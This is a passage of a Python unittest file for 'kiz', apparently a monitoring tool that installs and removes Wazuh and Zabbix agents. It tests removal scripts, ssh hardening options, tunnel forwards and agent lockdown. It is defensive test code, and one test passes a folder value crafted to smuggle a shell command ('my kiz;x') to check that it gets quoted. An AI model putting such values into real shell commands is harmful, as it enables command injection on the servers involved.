        self.assertIn("scan from this PC", out)                         # why the PC's settings are kept
        self.assertNotIn("remembers", out)                              # no list of folders or regions any more
        for kept in (".env.Ab12Cd", ".kiz-server"):
            self.assertTrue((self.root / kept).exists(), kept)          # listed, not removed


class AgentRemoveTest(unittest.TestCase):
    """scripts/agent-remove.sh: the line ./kiz uninstall prints for a server; removes only kiz's agents, only on
    the server it is for. Runs the real removal against a folder that stands for / and recorded package tools."""

    TOOLS = ("bash", "sed", "grep", "rm", "cat", "mkdir", "dirname", "env")

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        t = Path(self.tmp.name)
        self.root = t / "root"
        self.bin = t / "bin"
        self.bin.mkdir()
        self.log = t / "calls.log"
        for tool in self.TOOLS:
            (self.bin / tool).symlink_to(shutil.which(tool))

    def stub(self, name, body=""):
        f = self.bin / name
        f.write_text(f'#!{shutil.which("bash")}\necho "{name} $*" >> {self.log}\n{body}\n')
        f.chmod(0o755)

    def wazuh(self, name="app01", mark="conf"):
        """mark: "conf" (kiz's block in ossec.conf, from 2026-11-14), "opts" (only agent.remote_conf=0: not kiz's
        mark), None (an agent set up without kiz: Wazuh's own install writes agent_name too)."""
        conf = self.root / "var/ossec/etc/ossec.conf"
        conf.parent.mkdir(parents=True)
        conf.write_text(f"<ossec_config><client><enrollment><agent_name>{name}</agent_name></enrollment></client>"
                        f"</ossec_config>\n" + ("<!-- kiz-no-remote-upgrade: begin -->\n" if mark == "conf" else ""))
        (self.root / "var/ossec/etc/local_internal_options.conf").write_text(
            "agent.remote_conf=0\n" if mark == "opts" else "# local options\n")
        (self.root / "var/ossec/etc/client.keys").write_text("002 app01 any secret\n")

    def zabbix(self, name="app01"):
        d = self.root / "etc/zabbix/zabbix_agent2.d"
        d.mkdir(parents=True)
        (d / "kiz.conf").write_text(f"Server=\nServerActive=10.0.0.5\nHostname={name}\n")
        (self.root / "etc/zabbix/kiz.psk").write_text("ab" * 32)

    def run_it(self, name="app01"):
        self.stub("hostname", "echo pc01")
        script = REPO / "scripts" / "agent-remove.sh"
        return subprocess.run([str(self.bin / "bash"), "-c", f'source {shlex.quote(str(script))}; kiz_agent_remove "$1" "$2"', "-",
                               str(self.root), name], capture_output=True, text=True,
                              env={"PATH": str(self.bin)}, timeout=30)

    def calls(self):
        return self.log.read_text() if self.log.exists() else ""

    def apt(self, installed=("wazuh-agent", "zabbix-agent2", "zabbix-release"), state="installed", purge=""):
        self.stub("apt-get", purge)
        for tool in ("apt-mark", "systemctl"):
            self.stub(tool)
        cases = "".join(f'  "-W -f=\\${{db:Status-Status}} {p}") echo "{state}" ;;\n' for p in installed)
        self.stub("dpkg-query", f'case "$*" in\n{cases}  *) exit 1 ;;\nesac')
        for f in ("etc/apt/sources.list.d/wazuh.list", "usr/share/keyrings/wazuh.gpg"):
            (self.root / f).parent.mkdir(parents=True, exist_ok=True)
            (self.root / f).write_text("x")

    def test_removes_both_agents_their_keys_and_sources_on_the_server_it_is_for(self):
        self.wazuh(); self.zabbix(); self.apt()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        calls = self.calls()
        self.assertIn("apt-mark unhold wazuh-agent zabbix-agent2", calls)
        self.assertIn("apt-get purge -y -q wazuh-agent zabbix-agent2 zabbix-release", calls)
        for gone in ("var/ossec", "etc/zabbix/kiz.psk", "etc/zabbix/zabbix_agent2.d/kiz.conf",
                     "etc/apt/sources.list.d/wazuh.list", "usr/share/keyrings/wazuh.gpg"):
            self.assertFalse((self.root / gone).exists(), gone)    # the agent's key to kiz server goes too
        self.assertIn("app01", r.stdout)

    def test_the_kiz_agent_goes_with_kizs_wazuh_agent(self):
        self.wazuh(); self.apt(installed=("wazuh-agent",))
        for d in ("opt/kiz-agent", "var/lib/kiz-agent"):
            (self.root / d).mkdir(parents=True)
        (self.root / "opt/kiz-agent/kiz-agent").write_text("#!/bin/bash\n")
        (self.root / "opt/other").mkdir()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertFalse((self.root / "opt/kiz-agent").exists())
        self.assertFalse((self.root / "var/lib/kiz-agent").exists())
        self.assertTrue((self.root / "opt/other").exists())

    def test_a_wazuh_agent_not_kizs_keeps_a_kiz_agent_folder_too(self):
        self.wazuh(mark=None); self.zabbix(); self.apt()
        (self.root / "opt/kiz-agent").mkdir(parents=True)
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue((self.root / "opt/kiz-agent").exists())

    def test_stops_on_another_server_and_changes_nothing(self):
        self.wazuh("db01"); self.zabbix("db01"); self.apt()
        r = self.run_it("app01")
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("apt-get", self.calls())
        self.assertNotIn("apt-mark", self.calls())
        self.assertTrue((self.root / "etc/zabbix/kiz.psk").exists())
        self.assertTrue((self.root / "var/ossec/etc/client.keys").exists())
        self.assertIn("This line is for app01, but kiz's agents here (pc01) are named db01", r.stderr)
        self.assertIn("ssh app01", r.stderr)

    def test_one_agent_with_another_name_stops_the_other_too(self):
        self.wazuh("app01"); self.zabbix("db01"); self.apt()
        r = self.run_it("app01")
        self.assertNotEqual(r.returncode, 0)
        self.assertNotIn("apt", self.calls())

    def test_an_agent_kiz_did_not_set_up_is_left_alone_even_with_another_name(self):
        self.wazuh("corp-app01", mark=None)   # the user's own Wazuh (its install writes agent_name too)
        self.zabbix(); self.apt()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("apt-get purge -y -q zabbix-agent2 zabbix-release", self.calls())
        self.assertNotIn("wazuh-agent", self.calls())
        self.assertTrue((self.root / "var/ossec/etc/client.keys").exists())
        self.assertIn("not set up by kiz", r.stdout)                  # said, so nobody wonders why it stays

    def test_an_agent_with_only_remote_conf_off_is_not_kiz_s(self):
        # the setting alone is no mark: a person may set it on their own agent
        self.wazuh(mark="opts"); self.apt()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("wazuh-agent", self.calls())
        self.assertTrue((self.root / "var/ossec/etc/client.keys").exists())

    def test_nothing_from_kiz_here_says_which_machine_this_is_and_where_to_run_it(self):
        self.apt()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertNotIn("apt", self.calls())
        # run on the PC by mistake, it must not read as "app01 is clean"
        self.assertIn("There is no agent from kiz on this machine (pc01)", r.stdout)
        self.assertIn("If this machine is not app01, run the line on app01:", r.stdout)
        self.assertIn("ssh app01", r.stdout)

    def test_a_half_removed_package_is_purged_on_the_next_run(self):
        self.zabbix(); self.apt(installed=("zabbix-agent2", "zabbix-release"), state="config-files")
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("apt-get purge -y -q zabbix-agent2 zabbix-release", self.calls())

    def test_a_failed_purge_keeps_the_marks_and_says_what_to_do(self):
        self.wazuh(); self.zabbix(); self.apt(purge="exit 100")
        r = self.run_it()
        self.assertNotEqual(r.returncode, 0)
        self.assertTrue((self.root / "etc/zabbix/zabbix_agent2.d/kiz.conf").exists())   # the next run still finds it
        self.assertTrue((self.root / "var/ossec/etc/ossec.conf").exists())
        self.assertIn("apt-mark hold wazuh-agent zabbix-agent2 zabbix-release", self.calls())   # held again
        self.assertIn("could not remove the packages", r.stderr)
        self.assertIn("then run this line again on app01", r.stderr)

    def test_a_package_that_is_not_installed_is_not_named_to_apt(self):
        self.zabbix(); self.apt(installed=("zabbix-agent2",))    # zabbix-release unknown here: apt-get would fail
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("apt-get purge -y -q zabbix-agent2\n", self.calls())

    def dnf(self):
        self.stub("dnf"); self.stub("systemctl")
        self.stub("rpm", 'case "$*" in "-q wazuh-agent"|"-q zabbix-agent2"|"-q zabbix-release"|"-e "*) exit 0 ;;\n'
                         '  "-q gpg-pubkey --qf %{NAME}-%{VERSION}-%{RELEASE}\\t%{SUMMARY}\\n")\n'
                         "    printf 'gpg-pubkey-29111145-5d2f6da5\\tgpg(Wazuh.com (Wazuh Signing Key) <support@wazuh.com>)\\n"
                         "gpg-pubkey-b5333005-65a4ccd4\\tgpg(Zabbix LLC <packager@zabbix.com>)\\n"
                         "gpg-pubkey-fd431d51-4ae0493b\\tgpg(Red Hat, Inc. (release key 2) <security@redhat.com>)\\n' ;;\n"
                         '  *) exit 1 ;; esac')

    def test_only_the_signing_key_of_the_agent_removed_goes(self):
        # the Zabbix agent alone: Wazuh's packages still need Wazuh's key (CodeRabbit, PR #2)
        self.zabbix(); self.dnf()
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("rpm -e gpg-pubkey-b5333005-65a4ccd4\n", self.calls())

    def test_dnf_servers_too(self):
        self.wazuh(); self.zabbix(); self.dnf()
        repo = self.root / "etc/yum.repos.d/wazuh.repo"
        repo.parent.mkdir(parents=True)
        repo.write_text("[wazuh]\n")
        r = self.run_it()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn("dnf remove -y -q wazuh-agent zabbix-agent2 zabbix-release", self.calls())
        self.assertFalse(repo.exists())
        # the signing keys the setup trusted go too; the OS's own stay
        self.assertIn("rpm -e gpg-pubkey-29111145-5d2f6da5 gpg-pubkey-b5333005-65a4ccd4\n", self.calls())

    def test_as_a_user_it_stops_before_anything(self):
        if os.geteuid() == 0:   # before the run: as root it would go on and remove this machine's agents
            self.skipTest("running as root")
        self.apt()
        r = subprocess.run([str(self.bin / "bash"), str(REPO / "scripts" / "agent-remove.sh")], capture_output=True,
                           text=True, env={"PATH": str(self.bin), "KIZ_AGENT_NAME": "app01"}, timeout=30)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("run it as root (sudo): nothing was removed", r.stderr)
        self.assertEqual(self.calls(), "")

    def test_without_a_name_it_says_which_line_to_use(self):
        r = subprocess.run([str(self.bin / "bash"), str(REPO / "scripts" / "agent-remove.sh")], capture_output=True,
                           text=True, env={"PATH": str(self.bin)}, timeout=30)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("KIZ_AGENT_NAME", r.stderr)
        self.assertIn("./kiz uninstall", r.stderr)


class KizCoreDockerfileTest(unittest.TestCase):
    def test_no_build_step_may_fail_quietly(self):
        # In "a && b && c || true && d" the "|| true" covers a, b and c too: a failed apt-get would
        # still build an image, without Debian's security fixes
        run = (REPO / "kiz-core" / "Dockerfile").read_text()
        self.assertNotIn("|| true", run)
        self.assertIn("bash -euo pipefail", run)

    def test_no_third_party_python_code_reaches_the_image(self):
        # kiz-core uses the standard library only: pip, setuptools, wheel (and what they bundle) stay behind
        run = (REPO / "kiz-core" / "Dockerfile").read_text()
        self.assertIn("site-packages", run)
        self.assertNotRegex(run, r"COPY --from=build /usr/local/ ")


class HostfsPropagationTest(KizCliBase):
    """rslave (see disks mounted later) needs / to be a shared mount; on WSL2 / is private and
    "docker compose up" fails with "path / is mounted on / but it is not a shared or slave mount"."""

    def mode_when_root_is(self, propagation):
        self._installed()
        (self.root / "bin" / "docker").write_text('#!/usr/bin/env bash\necho "mode=$KIZ_HOSTFS_MODE"\n')
        (self.root / "bin" / "findmnt").write_text(f"#!/usr/bin/env bash\necho {propagation}\n")
        (self.root / "bin" / "findmnt").chmod(0o755)
        return self.kiz("top").stdout.strip()

    def test_shared_root_keeps_rslave(self):
        self.assertEqual(self.mode_when_root_is("shared"), "mode=ro,rslave")

    def test_private_root_reads_without_propagation(self):
        self.assertEqual(self.mode_when_root_is("private"), "mode=ro")

    def test_compose_takes_the_mode_from_kiz(self):
        self.assertIn("- /:/hostfs:${KIZ_HOSTFS_MODE:-ro}\n", (REPO / "compose.yaml").read_text())


class OnServerTest(unittest.TestCase):
    """scripts/on-server.sh: runs a ./kiz command on kiz server over SSH."""

    def test_the_folder_and_the_command_are_quoted(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "scripts").mkdir()
            shutil.copy(REPO / "scripts" / "on-server.sh", root / "scripts" / "on-server.sh")
            copy_ui_lib(root)
            (root / "bin").mkdir()
            (root / "bin" / "ssh").write_text('#!/usr/bin/env bash\nprintf "%s\\n" "${@: -1}"\n')
            (root / "bin" / "ssh").chmod(0o755)
            r = subprocess.run([str(root / "scripts" / "on-server.sh"), "./kiz", "aws-ingest", "a b"],
                               capture_output=True, text=True, timeout=30,
                               env={**os.environ, "PATH": f"{root / 'bin'}:{os.environ['PATH']}",
                                    "KIZ_SERVER": "monitor01", "KIZ_SERVER_DIR": "my kiz;x"})
            self.assertEqual(r.stdout.strip(), "cd 'my kiz;x' && ./kiz aws-ingest 'a b'")

    def test_what_remove_names_is_only_a_name_to_kiz_servers_shell(self):
        # the folder comes from a card, and so from the target; kiz server's user may have /bin/sh (dash)
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "scripts").mkdir()
            for name in ("on-server.sh", "remove.sh"):
                shutil.copy(REPO / "scripts" / name, root / "scripts" / name)
            copy_ui_lib(root)
            (root / "bin").mkdir()
            (root / "bin" / "ssh").write_text('#!/usr/bin/env bash\nexport HOME="$SERVER_HOME"; cd && exec dash -c "${@: -1}"\n')
            (root / "bin" / "ssh").chmod(0o755)
            for home in ("kiz", "it's\tkiz", "~/it's\tkiz"):   # kiz server's own folder ($KIZ_SERVER_DIR)
                folder = root / "home" / home.removeprefix("~/")
                folder.mkdir(parents=True, exist_ok=True)
                (folder / "kiz").write_text('#!/usr/bin/env bash\nprintf "%s\\0" "$@"\n')
                (folder / "kiz").chmod(0o755)
                for name in ScanHostSaysWhatItCannotCheckTest.ODD_NAMES:
                    with self.subTest(home=home, name=name):
                        r = subprocess.run([str(root / "scripts" / "remove.sh"), "app01", f"/srv/{name}"],
                                           capture_output=True, text=True, timeout=30,
                                           env={**os.environ, "PATH": f"{root / 'bin'}:{os.environ['PATH']}",
                                                "KIZ_SERVER": "kizsrv", "KIZ_SERVER_DIR": home, "SERVER_HOME": str(root / "home")})
                        self.assertEqual((r.returncode, r.stdout), (0, f"core\0forget\0app01\0--folder\0/srv/{name}\0"), r.stderr)
                        self.assertEqual(list(root.rglob("kiz-ran")), [])


class OnServerSshTest(unittest.TestCase):
    """scripts/on-server.sh logs in to kiz server with kiz's own ssh settings (docs/decisions.md 75.): an unknown or
    changed host key stops it (whatever the user's config says), and it hands kiz server neither the PC's ssh agent nor
    X11, nor uses a connection the user opened (ControlMaster)."""

    def test_kiz_server_is_reached_with_kizs_own_ssh_settings(self):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "scripts").mkdir()
            shutil.copy(REPO / "scripts" / "on-server.sh", root / "scripts" / "on-server.sh")
            copy_ui_lib(root)
            (root / "bin").mkdir()
            (root / "bin" / "ssh").write_text('#!/usr/bin/env bash\nprintf "%s\\n" "$@"\n')
            (root / "bin" / "ssh").chmod(0o755)
            r = subprocess.run([str(root / "scripts" / "on-server.sh"), "./kiz", "core", "secrets-skip"],
                               capture_output=True, text=True, timeout=30,
                               env={**os.environ, "PATH": f"{root / 'bin'}:{os.environ['PATH']}", "KIZ_SERVER": "kizsrv"})
            args = r.stdout.splitlines()
            opts = {args[i + 1] for i, a in enumerate(args) if a == "-o"}
            for want in ("BatchMode=yes", "StrictHostKeyChecking=yes", "ForwardAgent=no", "ForwardX11=no",
                         "ClearAllForwardings=yes", "ControlMaster=no", "ControlPath=none", "RemoteCommand=none",
                         "PermitLocalCommand=no", "ConnectTimeout=15"):
                self.assertIn(want, opts)
            self.assertIn("-T", args)   # a terminal there: ./kiz agent-key --print would refuse to print the key
            self.assertEqual(args[-2:], ["kizsrv", "cd kiz && ./kiz core secrets-skip"])

    def test_a_kiz_server_file_with_two_names_is_refused_not_joined(self):
        # each of kiz's commands must reach the same kiz server: scripts/scan-install.sh reads the same file
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "scripts").mkdir()
            shutil.copy(REPO / "scripts" / "on-server.sh", root / "scripts" / "on-server.sh")
            copy_ui_lib(root)
            (root / "bin").mkdir()
            (root / "bin" / "ssh").write_text('#!/usr/bin/env bash\necho "ssh $*"\n')
            (root / "bin" / "ssh").chmod(0o755)
            # this machine's ./kiz: on-server.sh runs it when no kiz server is named, which a bad name must not become
            (root / "kiz").write_text('#!/usr/bin/env bash\necho "ran here"\n')
            (root / "kiz").chmod(0o755)
            env = {k: v for k, v in os.environ.items() if k != "KIZ_SERVER"}
            env["KIZ_LOCAL"] = "1"   # not the development EC2 either
            env["PATH"] = f"{root / 'bin'}:{os.environ['PATH']}"
            for text, ok in (("kizsrv\n", True), ("  kizsrv  \n\n", True), ("kiz\nkiz-old\n", False), ("-x\n", False),
                             ("alpha\rbeta\n", False), ("alpha\0beta\n", False)):
                with self.subTest(text=text):
                    (root / ".kiz-server").write_text(text)
                    r = subprocess.run([str(root / "scripts" / "on-server.sh"), "./kiz", "status"], capture_output=True,
                                       text=True, timeout=30, env=env)
                    self.assertEqual(r.returncode == 0, ok, r.stderr)
                    if ok:
                        self.assertIn(" kizsrv cd kiz", r.stdout)
                    else:
                        self.assertNotIn("ssh", r.stdout)
                        self.assertNotIn("ran here", r.stdout)
                        self.assertTrue(".kiz-server" in r.stderr or "must not start with '-'" in r.stderr, r.stderr)


class ServerForwardsTest(unittest.TestCase):
    """A Host in ~/.ssh/config with LocalForward (README's `Host kiz`, the block ./kiz install prints) must not break
    ./kiz's own ssh to kiz server: the same ports, opened twice, end ssh (ExitOnForwardFailure), and while
    `ssh kiz` holds them every other ssh to kiz fails (2026-11-15 review)."""

    def run_it(self, script, *args, ssh_g=""):
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp)
            (root / "scripts").mkdir()
            shutil.copy(REPO / "scripts" / script, root / "scripts" / script)
            copy_ui_lib(root)
            (root / "bin").mkdir()
            (root / "bin" / "ssh").write_text('#!/usr/bin/env bash\nif [[ "$1" == -G ]]; then [[ "$SSH_G" == FAIL ]] && exit 255; printf "%b" "$SSH_G"; exit 0; fi\n'
                                              'printf "%s\\n" "$*" >> "$(dirname "$0")/../ssh.log"\n')
            (root / "bin" / "ssh").chmod(0o755)
            env = {**os.environ, "PATH": f"{root / 'bin'}:{os.environ['PATH']}", "KIZ_SERVER": "kiz", "SSH_G": ssh_g,
                   "KIZ_NO_BROWSER": "1"}
            r = subprocess.run([str(root / "scripts" / script), *args], capture_output=True, text=True, env=env,
                               cwd=root, timeout=30)
            self.assertEqual(r.returncode, 0, r.stderr)
            return (root / "ssh.log").read_text()

    # as `ssh -G` prints them (OpenSSH 9.6): the listen side in brackets, a bare port as it is
    FORWARDS = ("hostname 192.0.2.10\nlocalforward [127.0.0.1]:5490 [127.0.0.1]:5490\n"
                "localforward [localhost]:5491 [127.0.0.1]:5491\nlocalforward 5492 [127.0.0.1]:5492\n")

    def test_commands_on_kiz_server_drop_the_config_s_forwards(self):
        self.assertIn("-o ClearAllForwardings=yes", self.run_it("on-server.sh", "./kiz", "status"))
        for cmd in ("ssh", "status", "logs"):
            with self.subTest(cmd=cmd):
                self.assertIn("-o ClearAllForwardings=yes", self.run_it("server.sh", cmd, ssh_g=self.FORWARDS))

    def test_the_tunnel_uses_the_config_s_forwards_when_it_has_them(self):
        log = self.run_it("server.sh", "tunnel", ssh_g=self.FORWARDS)
        self.assertNotIn("-L", log)
        self.assertIn("-N", log)

    def test_the_tunnel_adds_only_the_ports_the_config_does_not_forward(self):
        # one port forwarded twice ends ssh (ExitOnForwardFailure); one not forwarded at all never opens
        log = self.run_it("server.sh", "tunnel", ssh_g="localforward [127.0.0.1]:5491 [127.0.0.1]:5491\n")
        self.assertIn("-L 5490:127.0.0.1:5490", log)
        self.assertNotIn("-L 5491", log)
        self.assertIn("-L 5492:127.0.0.1:5492", log)

    def test_a_port_is_matched_on_the_listen_side_only(self):
        # 15490 is the dev EC2's tunnel; a forward that only goes to 5490 does not take 5490 here
        log = self.run_it("server.sh", "tunnel", ssh_g="localforward [127.0.0.1]:15490 [127.0.0.1]:5490\n"
                                                       "localforward [127.0.0.1]:8080 [127.0.0.1]:5491\n")
        for port in (5490, 5491, 5492):
            self.assertIn(f"-L {port}:127.0.0.1:{port}", log)

    def test_a_forward_on_another_address_leaves_localhost_to_the_tunnel(self):
        # a LAN address does not listen on localhost, where the printed URLs point; any address (empty, *, 0.0.0.0,
        # ::) holds localhost's port too, so forwarding it again would end ssh. As `ssh -G` prints them, in the
        # config's case (OpenSSH 9.6, 2026-11-15 review)
        log = self.run_it("server.sh", "tunnel", ssh_g="localforward [192.168.1.20]:5490 [127.0.0.1]:5490\n"
                                                       "localforward []:5491 [127.0.0.1]:5491\n"
                                                       "localforward [LocalHost]:5492 [127.0.0.1]:5492\n")
        self.assertIn("-L 5490:127.0.0.1:5490", log)
        self.assertNotIn("-L 5491", log)
        self.assertNotIn("-L 5492", log)
        for bind in ("*", "0.0.0.0", "::", "::1"):
            with self.subTest(bind=bind):
                log = self.run_it("server.sh", "tunnel", ssh_g=f"localforward [{bind}]:5490 [127.0.0.1]:5490\n")
                self.assertNotIn("-L 5490", log)

    def test_the_tunnel_opens_the_ports_itself_otherwise(self):
        for ssh_g in ("hostname 192.0.2.10\n", "FAIL"):   # FAIL: ssh -G cannot read the config
            with self.subTest(ssh_g=ssh_g):
                log = self.run_it("server.sh", "tunnel", ssh_g=ssh_g)
                for port in (5490, 5491, 5492):
                    self.assertIn(f"-L {port}:127.0.0.1:{port}", log)


class WazuhAgentRemoteConfTest(unittest.TestCase):
    """scripts/wazuh-agent-setup.sh turns off the manager's centralized agent config (agent.conf).

    With it on (the Wazuh default), whoever controls the manager can make every agent read
    root-only files and send them (seen on a dev EC2, 2026-11-08). kiz does not use agent.conf.
    """

    def lock(self, text):
        with tempfile.TemporaryDirectory() as tmp:
            f = Path(tmp) / "local_internal_options.conf"
            if text is not None:
                f.write_text(text)
            for _ in range(2):   # re-running the setup must give the same file
                self.run_lock(f)
            return f.read_text().splitlines()

    def run_lock(self, f):
        r = subprocess.run(["bash", "-c", 'source "$1" && kiz_lock_remote_conf "$2"', "-",
                            str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(f)],
                           capture_output=True, text=True, env={"PATH": os.environ["PATH"]},
                           stdin=subprocess.DEVNULL, timeout=30)
        self.assertEqual(r.returncode, 0, r.stderr)

    def test_adds_it_and_keeps_the_other_options(self):
        lines = self.lock("# local options\nwazuh_command.remote_commands=0\n")
        self.assertEqual(lines, ["# local options", "wazuh_command.remote_commands=0", "agent.remote_conf=0"])

    def test_replaces_a_line_that_turns_it_back_on(self):
        lines = self.lock("agent.remote_conf=1\n  agent.remote_conf = 1\nlogcollector.remote_commands=0")
        self.assertEqual(lines, ["logcollector.remote_commands=0", "agent.remote_conf=0"])

    def test_creates_the_file_when_it_is_missing(self):
        self.assertEqual(self.lock(None), ["agent.remote_conf=0"])

    def test_a_file_someone_opened_up_goes_back_to_owner_only(self):
        with tempfile.TemporaryDirectory() as tmp:
            f = Path(tmp) / "local_internal_options.conf"
            f.write_text("agent.remote_conf=1\n")
            f.chmod(0o666)
            self.run_lock(f)
            self.assertEqual(f.stat().st_mode & 0o777, 0o640)

    def test_a_symlink_is_replaced_and_its_target_is_not_touched(self):
        # /var/ossec/etc belongs to the wazuh user, who could put a link there; root must not follow it
        with tempfile.TemporaryDirectory() as tmp:
            target = Path(tmp) / "elsewhere"
            target.write_text("agent.remote_conf=1\n")
            f = Path(tmp) / "local_internal_options.conf"
            f.symlink_to(target)
            self.run_lock(f)
            self.assertFalse(f.is_symlink())
            self.assertEqual(f.read_text(), "agent.remote_conf=0\n")
            self.assertEqual(target.read_text(), "agent.remote_conf=1\n")

    def test_no_temporary_file_is_left_behind(self):
        with tempfile.TemporaryDirectory() as tmp:
            f = Path(tmp) / "local_internal_options.conf"
            self.run_lock(f)
            self.assertEqual(sorted(x.name for x in Path(tmp).iterdir()), ["local_internal_options.conf"])

    def test_a_failure_halfway_keeps_the_old_file_and_no_temporary_file(self):
        with tempfile.TemporaryDirectory() as tmp:
            f = Path(tmp) / "local_internal_options.conf"
            f.write_text("agent.remote_conf=1\n")
            r = subprocess.run(["bash", "-c", 'source "$1"; chmod() { return 1; }; kiz_lock_remote_conf "$2"', "-",
                                str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(f)],
                               capture_output=True, text=True, env={"PATH": os.environ["PATH"]},
                               stdin=subprocess.DEVNULL, timeout=30)
            self.assertNotEqual(r.returncode, 0)
            self.assertEqual(f.read_text(), "agent.remote_conf=1\n")
            self.assertEqual(sorted(x.name for x in Path(tmp).iterdir()), ["local_internal_options.conf"])

    def test_the_setup_locks_it_before_the_agent_restarts(self):
        script = (REPO / "scripts" / "wazuh-agent-setup.sh").read_text()
        # again after the package (an install writes the file anew), before the restart
        call = script.rindex('kiz_lock_remote_conf "$opts"', 0, script.index("systemctl daemon-reload"))
        self.assertGreater(call, script.index('apt-get install -y -q --allow'))
        self.assertLess(call, script.index("systemctl restart wazuh-agent"))

    def test_an_installed_agent_is_locked_before_the_package_upgrade_restarts_it(self):
        script = (REPO / "scripts" / "wazuh-agent-setup.sh").read_text()
        self.assertLess(script.index('kiz_lock_remote_conf "$opts"'), script.index('apt-get install -y -q --allow'))


class WazuhAgentWatchKizTest(unittest.TestCase):
    """scripts/wazuh-agent-setup.sh on kiz server: the agent watches kiz's own files (.env, compose, scripts).

    Whoever changes them controls kiz (and every password in .env), and the agent's standard settings do
    not look there. Changes are reported at once (realtime), never with the content (.env holds secrets).
    """

    CONF = ("<ossec_config>\n  <client><server><address>127.0.0.1</address></server></client>\n"
            "  <syscheck>\n    <directories>/etc,/usr/bin</directories>\n  </syscheck>\n</ossec_config>\n")

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.conf = Path(self.tmp.name) / "ossec.conf"
        self.conf.write_text(self.CONF)
        self.conf.chmod(0o660)

    def watch(self, folder, pre=""):
        return subprocess.run(["bash", "-c", f'source "$1"; {pre} kiz_watch_kiz "$2" "$3"', "-",
                               str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.conf), folder],
                              capture_output=True, text=True, env={"PATH": os.environ["PATH"]},
                              stdin=subprocess.DEVNULL, timeout=30)

    def syscheck(self):
        import xml.etree.ElementTree as ET
        root = ET.fromstring("<r>" + re.sub(r"<!--.*?-->", "", self.conf.read_text(), flags=re.S) + "</r>")
        return root.findall("./ossec_config/syscheck")

    def test_kiz_files_are_watched_at_once_and_their_content_is_never_sent(self):
        r = self.watch("/opt/kiz")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(self.conf.read_text().startswith(self.CONF))          # the rest of the file is kept
        mine = self.syscheck()[-1]
        watched = {}
        for d in mine.findall("directories"):
            self.assertEqual(d.get("realtime"), "yes")
            self.assertEqual(d.get("report_changes"), "no")                   # a diff of .env would send secrets
            self.assertEqual(d.get("check_sha256sum"), "yes")
            self.assertNotEqual(d.get("check_all"), "yes")                    # not the time: files are rewritten unchanged
            for path in d.text.split(","):
                watched[path] = d.get("recursion_level")
        self.assertEqual(watched["/opt/kiz"], "0")                            # .env, compose.yaml, versions.env, kiz; not .git
        for sub in ("scripts", "compose", "config", "kiz-core/kiz_core"):
            self.assertIn(f"/opt/kiz/{sub}", watched)
        self.assertNotIn("/opt/kiz/vendor", watched)

    def test_running_it_again_or_for_a_moved_folder_leaves_one_block(self):
        for folder in ("/opt/kiz", "/opt/kiz", "/srv/kiz2"):
            self.assertEqual(self.watch(folder).returncode, 0)
        text = self.conf.read_text()
        self.assertEqual(text.count("kiz-watch: begin"), 1)
        self.assertNotIn("/opt/kiz", text)
        self.assertIn("/srv/kiz2/scripts", text)
        self.assertEqual(len(self.syscheck()), 2)

    def test_a_folder_name_that_would_break_the_settings_is_refused(self):
        for folder in ("/opt/ki<z", "/opt/a,b", "/opt/a&b", "relative/kiz", ""):
            r = self.watch(folder)
            self.assertNotEqual(r.returncode, 0, folder)
            self.assertEqual(self.conf.read_text(), self.CONF, folder)

    def test_the_file_keeps_its_mode_and_no_temporary_file_is_left(self):
        self.assertEqual(self.watch("/opt/kiz").returncode, 0)
        self.assertEqual(self.conf.stat().st_mode & 0o777, 0o660)
        self.assertEqual([x.name for x in Path(self.tmp.name).iterdir()], ["ossec.conf"])

    def test_a_failure_halfway_keeps_the_old_file(self):
        r = self.watch("/opt/kiz", pre="mv() { return 1; };")
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(self.conf.read_text(), self.CONF)
        self.assertEqual([x.name for x in Path(self.tmp.name).iterdir()], ["ossec.conf"])

    def test_the_setup_does_it_on_kiz_server_before_the_agent_restarts(self):
        script = (REPO / "scripts" / "wazuh-agent-setup.sh").read_text()
        call = script.index('kiz_watch_kiz "$conf" "$KIZ_WATCH"')
        self.assertLess(call, script.index("systemctl restart wazuh-agent"))
        self.assertIn('if [[ -n "${KIZ_WATCH:-}" ]]', script)                 # other servers have no kiz folder


class WazuhAgentRefusesRemoteUpgradesTest(unittest.TestCase):
    """scripts/wazuh-agent-setup.sh: the agent refuses Wazuh's remote upgrade (docs/decisions.md, 64.).

    On a dev EC2 (Wazuh 4.14.9) the manager's agent_upgrade -F -v v4.14.8 put the agent back on the older
    version: a taken-over kiz server could put a vulnerable version on every server, as root. The agent has
    no setting to refuse only older versions. The remote upgrade also dropped the apt hold.
    """

    CONF = WazuhAgentWatchKizTest.CONF

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.conf = Path(self.tmp.name) / "ossec.conf"
        self.conf.write_text(self.CONF)
        self.conf.chmod(0o660)

    def refuse(self, pre=""):
